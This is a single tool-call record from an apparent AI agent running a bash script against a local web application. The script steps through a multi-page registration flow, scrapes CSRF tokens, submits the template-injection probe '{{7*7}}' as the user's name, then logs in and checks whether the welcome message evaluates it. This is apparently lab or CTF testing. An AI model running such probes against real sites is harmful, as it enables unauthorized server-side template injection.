# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/reg4.sh \u003c\u003c 'SCRIPT'\n#!/bin/bash\nB=http://127.0.0.1:32823\nJ=/tmp/r4.txt\nrm -f $J\ntok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*' \"$1\" | cut -d'\"' -f3; }\ncurl -s -c $J $B/accounts/register/step1/ -o /tmp/c1.html; P=$(tok /tmp/c1.html)\ncurl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode 'name={{7*7}}' --data-urlencode 'password=SuperSecurePass123' $B/accounts/register/step1/ -o /dev/null -w 's1:%{http_code}\\n'\ncurl -s -b $J -c $J $B/accounts/register/step2/ -o /tmp/c2.html; P2=$(tok /tmp/c2.html)\ncurl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P2\" --data-urlencode 'email=r4@test.local' $B/accounts/register/step2/ -o /dev/null -w 's2:%{http_code}\\n'\ncurl -s -b $J -c $J $B/accounts/register/step3/ -o /tmp/c3.html; P3=$(tok /tmp/c3.html); echo P3=$P3\ncurl -s -b $J -c $J -d \"csrfmiddlewaretoken=$P3\" $B/accounts/register/step3/ -o /tmp/c3out.html -w 's3:%{http_code}\\n'\ngrep -c Complete /tmp/c3out.html\ncurl -s -b $J -c $J $B/accounts/login/ -o /tmp/c4.html; PL=$(tok /tmp/c4.html)\ncurl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$PL\" --data-urlencode 'username=r4@test.local' --data-urlencode 'password=SuperSecurePass123' $B/accounts/login/ -o /dev/null -w 'login:%{http_code}\\n'\ncurl -s -b $J -c $J -L $B/accounts/home/ -o /tmp/ch.html\ngrep -o 'Welcome, [^\u003c]*' /tmp/ch.html\nexit 0\nSCRIPT\nbash /tmp/reg4.sh"},"identifier":"ssti_reg_retry_escaped"}
```

